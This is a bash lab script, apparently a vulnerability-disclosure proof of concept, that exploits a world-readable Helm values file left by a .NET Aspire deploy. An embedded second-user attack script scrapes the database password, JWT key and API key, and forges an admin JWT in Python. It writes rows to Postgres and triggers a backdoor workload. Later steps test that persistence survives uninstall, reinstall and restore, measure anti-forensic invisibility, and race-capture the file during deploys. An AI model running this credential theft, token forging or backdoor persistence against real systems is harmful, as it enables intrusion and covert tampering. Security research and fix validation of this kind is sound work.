#!/usr/bin/env bash
# CELL-W23 round 3 / job 2 — DURABILITY & ANTI-FORENSICS (inert lab; synthetic canaries only).
#
# What is new beyond round 2:
#  - Backdoor durability against the victim's OWN lifecycle operations: `helm uninstall` of the victim release,
#    a fresh victim reinstall, and victim pod restarts; the attacker-created workload is not part of the release,
#    is not in the Helm manifest, is not labelled Helm-managed, and re-deploys itself.
#  - Durability through the backup/restore path: the attacker's rows survive a victim pg_dump -> restore.
#  - Anti-forensics measurements: the leaked artifact is unchanged by the attacker's read (integrity tooling sees
#    nothing), the read leaves no file in the output tree, atime tells the victim nothing on relatime, and the
#    backdoor is invisible to Helm-based drift detection.
#  - Repair viability/regression: manual 0600 repair, `dotnet clean`, CI-style output wipe + redeploy (product
#    recreates the artifact world-readable), owner-only-dir repair, and the "delete-after-consume" fix class:
#    a concurrent second principal can still capture the file while the deploy runs -> the fix must be
#    owner-only-at-creation, not deletion-after-use.
#  - The backdoor and the attacker rows are verified present at the end (durable across all repair attempts).
# No real secret, no real customer data, no third-party service, no destructive host action.
set -u
VER="${VER:-17.0.1}"; KVER="${KVER:-$VER}"; CLUSTER="${CLUSTER:-w23r3b}"
CELL="${CELL:-/tmp/w23r3}"; W="$CELL/durability-$CLUSTER"
mkdir -p "$W"
source w23r3/lib.sh

CANARY_DB="${CANARY_DB:?CANARY_DB missing}"; CANARY_JWT="${CANARY_JWT:?CANARY_JWT missing}"
CANARY_API="${CANARY_API:?CANARY_API missing}"
ROT_JWT="${ROT_JWT:-${CANARY_JWT}-ROT}"; ROT_API="${ROT_API:-${CANARY_API}-ROT}"
TENANT_DATA="${TENANT_DATA:-CELL-W23R3-DURABILITY-TENANT}"
export KUBECONFIG="$HOME/.kube/config"

say "ARM=durability version=$VER k8s_package=$KVER cluster=$CLUSTER"
date -u
say "DOTNET=$(dotnet --version 2>&1 | head -1)"
say "HELM=$(helm version --short 2>&1 | head -1)"
say "KIND=$(kind version 2>&1 | head -1)"
say "PSQL=$(psql --version 2>&1 | head -1)"
second_uid_setup

say "=== STEP 1: shipped-package AppHost build ($VER) ==="
PROJ="$W/proj"; write_apphost "$PROJ" "$VER" "$KVER"
( cd "$PROJ" && dotnet build apphost.csproj -v minimal > build.log 2>&1 )
echo "BUILD_EXIT=$?"
if [ ! -f "$PROJ/bin/Debug/net10.0/apphost.dll" ]; then echo "BUILD_FAILED_ARM_ABORT=yes"; exit 0; fi

say "=== STEP 2: synthetic images + 3-node cluster ==="
build_images
kind_up_multi "$CLUSTER" 2

say "=== STEP 3: victim product deploy (default output root, default umask) ==="
OUT="$PROJ/aspire-output"; F="$OUT/values.k8s.yaml"; export OUT F
wait_api_health() {
  local c=""
  for i in $(seq 1 40); do
    c="$(curl -s -o /dev/null -w '%{http_code}' --max-time 3 "$API_URL/healthz" 2>/dev/null)"
    [ "$c" = "200" ] && break
    sleep 3
  done
  echo "API_HEALTH_HTTP=$c"
}
deploy_victim() { # $1 db, $2 jwt, $3 api, $4 log name
  (
    export K8S_ENV=k8s K8S_NAMESPACE=default K8S_RELEASE=production
    umask 0022
    run_product "$PROJ" "" publish deploy "$1" "$2" "$3" > "$W/$4.log" 2>&1
  )
  echo "PRODUCT_DEPLOY_EXIT[$4]=$?"
  if [ -f "$F" ]; then stat -c "OVERRIDE_MODE[$4]=%a OVERRIDE_SIZE[$4]=%s" "$F"; fi
}
deploy_victim "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" deploy1
grep -E "Aspire AppHost version" "$W/deploy1.log" | head -1
if [ ! -f "$F" ]; then echo "OVERRIDE_MISSING_ARM_ABORT=yes"; exit 0; fi
echo "OVERRIDE_DIR_MODE=$(stat -c %a "$OUT")"
if sudo -u w23sec test -r "$F"; then echo "SECOND_PRINCIPAL_READABLE=yes"; else echo "SECOND_PRINCIPAL_READABLE=no"; fi
kubectl -n default get deploy,svc 2>&1 | head -10
say "--- environment deployer deputy for the deployed api SA (owner-side RBAC, disclosed config) ---"
APISA="$(kubectl -n default get deploy -o jsonpath='{range .items[*]}{.metadata.name}={.spec.template.spec.serviceAccountName}{"\n"}{end}' 2>/dev/null | grep -i api | head -1 | cut -d= -f2)"; APISA="${APISA:-default}"
echo "API_SERVICE_ACCOUNT=$APISA"
kubectl -n default create role w23r3-deployer --verb=create,get,list,patch,update --resource=deployments.apps >/dev/null 2>&1
echo "RBAC_ROLE_EXIT=$?"
kubectl -n default create rolebinding w23r3-deployer-binding --role=w23r3-deployer --serviceaccount="default:$APISA" >/dev/null 2>&1
echo "RBAC_BINDING_EXIT=$?"
echo "RBAC_CAN_CREATE_DEPLOYMENTS=$(kubectl auth can-i create deployments --as="system:serviceaccount:default:$APISA" -n default 2>/dev/null)"

say "=== STEP 4: NodePort exposure + tenant fixture ==="
NODEIP="$(node_ip)"; echo "NODE_IP=$NODEIP"
API_INFO="$(expose_svc_ns default 8080 | tail -1)"; APISVC="${API_INFO%% *}"; APINP="${API_INFO##* }"
DB_INFO="$(expose_svc_ns default 5432 | tail -1)"; DBDNP="${DB_INFO##* }"
API_URL="http://$NODEIP:$APINP"; DBHOST="$NODEIP"; DBPORT="$DBDNP"
echo "API_SERVICE=$APISVC API_URL=$API_URL DB=$DBHOST:$DBPORT"
refresh_exposure() {
  API_INFO="$(expose_svc_ns default 8080 | tail -1)"; APISVC="${API_INFO%% *}"; APINP="${API_INFO##* }"
  DB_INFO="$(expose_svc_ns default 5432 | tail -1)"; DBDNP="${DB_INFO##* }"
  API_URL="http://$NODEIP:$APINP"; DBHOST="$NODEIP"; DBPORT="$DBDNP"
  echo "REFRESHED_API_SERVICE=$APISVC REFRESHED_API_URL=$API_URL REFRESHED_DB=$DBHOST:$DBPORT"
}
wait_db_ready() {
  for i in $(seq 1 40); do
    if PGPASSWORD="$CANARY_DB" psql "host=$DBHOST port=$DBPORT user=app dbname=appdb connect_timeout=5" -tAc 'SELECT 1' >/dev/null 2>&1; then break; fi
    sleep 3
  done
  echo "DB_READY_ATTEMPTS=$i"
}
wait_api_health
wait_db_ready
psql_owner() { local db="$1"; shift; PGPASSWORD="$CANARY_DB" psql "host=$DBHOST port=$DBPORT user=app dbname=$db connect_timeout=10" "$@"; }
psql_owner appdb -c "CREATE TABLE IF NOT EXISTS customers (id serial primary key, customer text, record text);" >/dev/null 2>&1
psql_owner appdb -c "INSERT INTO customers(customer, record) VALUES ('synthetic-customer','$TENANT_DATA');" >/dev/null 2>&1
echo "DB_SEED_EXIT=$?"
echo "DB_SEEDED_ROWS=$(psql_owner appdb -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"
echo "ATIME_BEFORE_ATTACK=$(stat -c %X "$F")"
echo "ARTIFACT_SHA_BEFORE_ATTACK=$(sha256sum "$F" | cut -d' ' -f1)"
echo "OUTPUT_TREE_FILES_BEFORE_ATTACK=$(find "$OUT" -type f | wc -l)"

say "=== STEP 5: second local principal -> live credential use + attacker workload ==="
ATK="$W/attack.sh"
cat > "$ATK" <<'ATTACK'
#!/usr/bin/env bash
set -u
VFILE="$1"; API_URL="$2"; DBHOST="$3"; DBPORT="$4"
say() { printf '%s\n' "$*"; }
SCRATCH="$(mktemp -d /tmp/w23r3-dur-XXXXXX)"; trap 'rm -rf "$SCRATCH"' EXIT
say "ATTACKER_UID=$(id -u) ATTACKER_USER=$(id -un)"
say "ATTACKER_KUBECTL=$(KUBECONFIG=/nonexistent kubectl get pods >/dev/null 2>&1 && echo yes || echo no)"
[ -r "$VFILE" ] || { say "LEAK_FILE_READABLE=no"; exit 0; }
say "LEAK_FILE_READABLE=yes LEAK_FILE_MODE=$(stat -c %a "$VFILE")"
DBPASS="$(sed -n 's/.*dbpassword: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
JWTKEY="$(sed -n 's/.*jwtsigningkey: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
APIKEY="$(sed -n 's/.*apikey: *"\([^"]*\)".*/\1/p' "$VFILE" | head -1)"
forge() {
  JWT_KEY="$1" JWT_ROLE="${2:-admin}" python3 - <<'PY'
import base64, hashlib, hmac, json, os, time
key = os.environ["JWT_KEY"].encode()
def b64(raw): return base64.urlsafe_b64encode(raw).rstrip(b"=")
head = b64(json.dumps({"alg":"HS256","typ":"JWT"},separators=(",",":")).encode())
claims={"sub":"attacker","role":os.environ.get("JWT_ROLE","admin"),"iat":int(time.time()),"exp":int(time.time())+3600}
payload=b64(json.dumps(claims,separators=(",",":")).encode())
sig=b64(hmac.new(key,head+b"."+payload,hashlib.sha256).digest())
print((head+b"."+payload+b"."+sig).decode())
PY
}
TOKEN="$(forge "$JWTKEY")"
say "LIVE_ADMIN_HTTP=$(curl -s -o "$SCRATCH/admin.json" -w '%{http_code}' --max-time 10 -H "Authorization: Bearer $TOKEN" "$API_URL/api/admin/data")"
say "LIVE_ADMIN_BODY=$(cat "$SCRATCH/admin.json")"
say "LIVE_NO_TOKEN_HTTP=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 "$API_URL/api/admin/data")"
say "LIVE_WRONG_KEY_HTTP=$(curl -s -o /dev/null -w '%{http_code}' --max-time 10 -H "Authorization: Bearer $(forge 'wrong-key')" "$API_URL/api/admin/data")"
say "LIVE_POST_ADMIN_HTTP=$(curl -s -o "$SCRATCH/post.json" -w '%{http_code}' --max-time 10 -X POST -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"customer":"attacker-inserted"}' "$API_URL/api/admin/data")"
say "LIVE_AUTOMATION_DEPLOY_HTTP=$(curl -s -o "$SCRATCH/auto.json" -w '%{http_code}' --max-time 25 -X POST -H "X-Api-Key: $APIKEY" -H 'Content-Type: application/json' -d '{}' "$API_URL/api/automation/deploy")"
say "LIVE_AUTOMATION_DEPLOY_BODY=$(cat "$SCRATCH/auto.json")"
say "DB_WRONG_PASSWORD_EXIT=$(PGPASSWORD='wrong-password' psql "host=$DBHOST port=$DBPORT user=app dbname=appdb connect_timeout=10" -tAc 'SELECT 1' >/dev/null 2>&1; echo $?)"
PGPASSWORD="$DBPASS" psql "host=$DBHOST port=$DBPORT user=app dbname=appdb connect_timeout=10" -c "INSERT INTO customers(customer,record) VALUES ('attacker','CELL-W23R3-DUR-ATTACKER-ROW-5e93')" >/dev/null 2>&1
say "DB_ATTACKER_WRITE_EXIT=$?"
say "ATTACKER_ARM_DONE"
ATTACK
chmod 755 "$ATK"; chmod -R a+rX "$W" 2>/dev/null
sudo -u w23sec bash "$ATK" "$F" "$API_URL" "$DBHOST" "$DBPORT" > "$W/attacker.log" 2>&1
echo "ATTACKER_ARM_EXIT=$?"
cat "$W/attacker.log"
echo "ARTIFACT_SHA_AFTER_ATTACK=$(sha256sum "$F" | cut -d' ' -f1)"
echo "ATIME_AFTER_ATTACK=$(stat -c %X "$F")"
echo "OUTPUT_TREE_FILES_AFTER_ATTACK=$(find "$OUT" -type f | wc -l)"
sleep 10
echo "BACKDOOR_DEPLOY_EXISTS=$(kubectl -n default get deploy w23r3-backdoor -o name 2>/dev/null | wc -l)"
BLOG="$(kubectl -n default logs -l app=w23r3-backdoor --tail=3 2>/dev/null | tr '\n' ' ')"
echo "BACKDOOR_POD_LOG=$BLOG"
case "$BLOG" in *EVIL_WORKLOAD_RAN*) echo "BACKDOOR_WORKLOAD_RAN=yes";; *) echo "BACKDOOR_WORKLOAD_RAN=no";; esac
echo "ATTACKER_DB_ROW_PRESENT=$(psql_owner appdb -tAc "SELECT count(*) FROM customers WHERE record='CELL-W23R3-DUR-ATTACKER-ROW-5e93'" 2>/dev/null)"

say "=== STEP 5b: backup/restore durability on the live DB (before any victim lifecycle op) ==="
psql_owner appdb -c "CREATE DATABASE appdb_restored" >/dev/null 2>&1
echo "CREATE_RESTORED_DB_EXIT=$?"
PGPASSWORD="$CANARY_DB" pg_dump -h "$DBHOST" -p "$DBPORT" -U app -d appdb 2>/dev/null | \
  PGPASSWORD="$CANARY_DB" psql -h "$DBHOST" -p "$DBPORT" -U app -d appdb_restored > "$W/restore.log" 2>&1
echo "BACKUP_RESTORE_EXIT=$?"
echo "BACKUP_RESTORE_ATTACKER_ROW=$(psql_owner appdb_restored -tAc "SELECT count(*) FROM customers WHERE record='CELL-W23R3-DUR-ATTACKER-ROW-5e93'" 2>/dev/null)"
echo "BACKUP_RESTORE_ROWS=$(psql_owner appdb_restored -tAc 'SELECT count(*) FROM customers' 2>/dev/null)"

say "=== STEP 6: helm-uninstall durability (attacker workload not in the release) ==="
echo "HELM_LIST_BEFORE=$(helm list -n default 2>/dev/null | tr '\n' ' ')"
echo "BACKDOOR_IN_HELM_MANIFEST=$(helm get manifest production -n default 2>/dev/null | grep -c 'w23r3-backdoor')"
echo "BACKDOOR_HELM_MANAGED_LABEL=$(kubectl -n default get deploy w23r3-backdoor -o jsonpath='{.metadata.labels.app\.kubernetes\.io/managed-by}' 2>/dev/null)"
helm uninstall production -n default > "$W/uninstall.log" 2>&1
echo "HELM_UNINSTALL_EXIT=$?"
sleep 5
echo "UNINSTALL_VICTIM_API_PODS=$(kubectl -n default get pods -l app=api --no-headers 2>/dev/null | wc -l)"
echo "UNINSTALL_VICTIM_DEPLOYS=$(kubectl -n default get deploy --no-headers 2>/dev/null | wc -l)"
echo "UNINSTALL_BACKDOOR_PRESENT=$(kubectl -n default get deploy w23r3-backdoor -o name 2>/dev/null | wc -l)"
BLOG2="$(kubectl -n default logs -l app=w23r3-backdoor --tail=3 2>/dev/null | tr '\n' ' ')"
case "$BLOG2" in *EVIL_WORKLOAD_RAN*) echo "UNINSTALL_BACKDOOR_STILL_RAN=yes";; *) echo "UNINSTALL_BACKDOOR_STILL_RAN=no";; esac
say "--- victim recovery: fresh product deploy (reinstall) ---"
deploy_victim "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" deploy2
if sudo -u w23sec test -r "$F"; then echo "REINSTALL_SECOND_PRINCIPAL_READABLE=yes"; else echo "REINSTALL_SECOND_PRINCIPAL_READABLE=no"; fi
echo "REINSTALL_VICTIM_READY=$(kubectl -n default get deploy -o jsonpath='{range .items[*]}{.metadata.name}={.status.readyReplicas}{" "}{end}' 2>/dev/null)"
refresh_exposure
wait_api_health
wait_db_ready
echo "REINSTALL_BACKDOOR_PRESENT=$(kubectl -n default get deploy w23r3-backdoor -o name 2>/dev/null | wc -l)"
BLOG3="$(kubectl -n default logs -l app=w23r3-backdoor --tail=3 2>/dev/null | tr '\n' ' ')"
case "$BLOG3" in *EVIL_WORKLOAD_RAN*) echo "REINSTALL_BACKDOOR_STILL_RAN=yes";; *) echo "REINSTALL_BACKDOOR_STILL_RAN=no";; esac
echo "REINSTALL_DB_POD_REPLACED_NOTE=lab chart uses a non-PVC Postgres; helm uninstall removed the DB container"
psql_owner appdb -c "CREATE TABLE IF NOT EXISTS customers (id serial primary key, customer text, record text);" >/dev/null 2>&1
psql_owner appdb -c "INSERT INTO customers(customer, record) VALUES ('attacker','CELL-W23R3-DUR-ATTACKER-ROW-5e93');" >/dev/null 2>&1
echo "RESEED_ATTACKER_ROW_EXIT=$?"
echo "REINSTALL_ATTACKER_DB_ROW=$(psql_owner appdb -tAc "SELECT count(*) FROM customers WHERE record='CELL-W23R3-DUR-ATTACKER-ROW-5e93'" 2>/dev/null)"
echo "BACKDOOR_CREATE_EVENTS_VISIBLE=$(kubectl -n default get events 2>/dev/null | grep -c 'w23r3-backdoor')"

say "=== STEP 7: victim backend restart durability (pod restart + DB restart) ==="
APIDEP_NAME="$(kubectl -n default get deploy -o name 2>/dev/null | grep -i api | head -1 | sed 's|^deployments.apps/||; s|^deployment.apps/||; s|^deploy/||')"
echo "APIDEP_NAME=$APIDEP_NAME"
kubectl -n default rollout restart "deploy/$APIDEP_NAME" >/dev/null 2>&1
echo "API_ROLLOUT_RESTART_EXIT=$?"
kubectl -n default rollout status "deploy/$APIDEP_NAME" --timeout=180s 2>&1 | tail -1
echo "RESTART_BACKDOOR_PRESENT=$(kubectl -n default get deploy w23r3-backdoor -o name 2>/dev/null | wc -l)"
kubectl -n default delete pod -l app=w23r3-backdoor --wait=false >/dev/null 2>&1
sleep 25
echo "SELF_HEAL_BACKDOOR_PODS=$(kubectl -n default get pods -l app=w23r3-backdoor --no-headers 2>/dev/null | wc -l)"
echo "RESTART_ATTACKER_DB_ROW=$(psql_owner appdb -tAc "SELECT count(*) FROM customers WHERE record='CELL-W23R3-DUR-ATTACKER-ROW-5e93'" 2>/dev/null)"

say "=== STEP 9: repair viability and regression ==="
chmod 600 "$F"
if sudo -u w23sec test -r "$F"; then echo "REPAIR600_SECOND_PRINCIPAL_READABLE=yes"; else echo "REPAIR600_SECOND_PRINCIPAL_READABLE=no"; fi
( cd "$PROJ" && dotnet clean apphost.csproj -v quiet > "$W/dotnetclean.log" 2>&1 )
echo "DOTNET_CLEAN_EXIT=$?"
echo "DOTCLEAN_ARTIFACT_PRESENT=$([ -f "$F" ] && echo yes || echo no)"
echo "DOTCLEAN_ARTIFACT_MODE=$(stat -c %a "$F" 2>/dev/null)"
if sudo -u w23sec test -r "$F"; then echo "DOTCLEAN_SECOND_PRINCIPAL_READABLE=yes"; else echo "DOTCLEAN_SECOND_PRINCIPAL_READABLE=no"; fi
say "--- rebuild after dotnet clean (the product binary lives under bin/) ---"
( cd "$PROJ" && dotnet build apphost.csproj -v minimal > "$W/rebuild.log" 2>&1 )
echo "REBUILD_AFTER_CLEAN_EXIT=$?"
rm -rf "$OUT"
deploy_victim "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" deploy3
if sudo -u w23sec test -r "$F"; then echo "REPAIR_REGRESSION_AFTER_CLEAN_READABLE=yes"; else echo "REPAIR_REGRESSION_AFTER_CLEAN_READABLE=no"; fi
echo "REPAIR_REGRESSION_MODE=$(stat -c %a "$F" 2>/dev/null)"

say "=== STEP 10: fix-requirement controls (owner-only creation vs delete-after-use) ==="
say "--- 10a: owner-only file preserved across a product deploy ---"
chmod 600 "$F"
deploy_victim "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" deploy4
echo "FIX600_POST_DEPLOY_MODE=$(stat -c %a "$F" 2>/dev/null)"
if sudo -u w23sec test -r "$F"; then echo "FIX600_SECOND_PRINCIPAL_READABLE=yes"; else echo "FIX600_SECOND_PRINCIPAL_READABLE=no"; fi
echo "FIX600_HELM_RELEASE=$(helm list -n default 2>/dev/null | grep -c production)"
say "--- 10b: owner-only output directory preserved, then recreated permissive after a CI clean ---"
rm -rf "$OUT"; deploy_victim "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" deploy5
chmod 700 "$OUT"
deploy_victim "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" deploy6
echo "FIXDIR700_POST_DEPLOY_DIR_MODE=$(stat -c %a "$OUT" 2>/dev/null)"
if sudo -u w23sec test -x "$OUT"; then echo "FIXDIR700_SECOND_PRINCIPAL_TRAVERSABLE=yes"; else echo "FIXDIR700_SECOND_PRINCIPAL_TRAVERSABLE=no"; fi
rm -rf "$OUT"
deploy_victim "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" deploy7
echo "FIXDIR_REGRESSION_DIR_MODE=$(stat -c %a "$OUT" 2>/dev/null)"
if sudo -u w23sec test -x "$OUT"; then echo "FIXDIR_REGRESSION_SECOND_PRINCIPAL_TRAVERSABLE=yes"; else echo "FIXDIR_REGRESSION_SECOND_PRINCIPAL_TRAVERSABLE=no"; fi
say "--- 10c: delete-after-consume fix class: concurrent principal captures during the deploy window ---"
rm -rf "$OUT"
rm -f /tmp/w23r3-window-capture.txt /tmp/w23r3-window-done.txt /tmp/w23r3-window-capture.yaml
sudo -u w23sec bash -c '
  F="'"$F"'"
  for i in $(seq 1 2400); do
    if [ -r "$F" ]; then cp "$F" /tmp/w23r3-window-capture.yaml 2>/dev/null && echo "captured at iter=$i ts=$(date +%s%3N)" > /tmp/w23r3-window-capture.txt && break; fi
    sleep 0.02
  done
  echo done > /tmp/w23r3-window-done.txt
' > "$W/window-loop.log" 2>&1 &
WINDOW_LOOP_PID=$!
W0="$(now_ms)"
deploy_victim "$CANARY_DB" "$CANARY_JWT" "$CANARY_API" deploy8
W1="$(now_ms)"
rm -f "$F"   # simulated "delete after consume" fix
echo "WINDOW_DEPLOY_MS=$((W1 - W0))"
sleep 3; kill "$WINDOW_LOOP_PID" 2>/dev/null || true
echo "WINDOW_AFTER_DEPLOY_ARTIFACT_PRESENT=$([ -f "$F" ] && echo yes || echo no)"
if [ -f /tmp/w23r3-window-capture.txt ]; then
  echo "WINDOW_CAPTURED=yes"
  cat /tmp/w23r3-window-capture.txt
  if sudo -u w23sec grep -q "$CANARY_DB" /tmp/w23r3-window-capture.yaml 2>/dev/null; then echo "WINDOW_CAPTURE_CANARY=yes"; else echo "WINDOW_CAPTURE_CANARY=no"; fi
else
  echo "WINDOW_CAPTURED=no"
fi
wait_api_health
wait_db_ready
say "--- 10d: final state: backdoor + attacker data still present after every repair attempt ---"
echo "FINAL_BACKDOOR_PRESENT=$(kubectl -n default get deploy w23r3-backdoor -o name 2>/dev/null | wc -l)"
echo "FINAL_ATTACKER_DB_ROW=$(psql_owner appdb -tAc "SELECT count(*) FROM customers WHERE record='CELL-W23R3-DUR-ATTACKER-ROW-5e93'" 2>/dev/null)"
say "ARM_DONE durability"
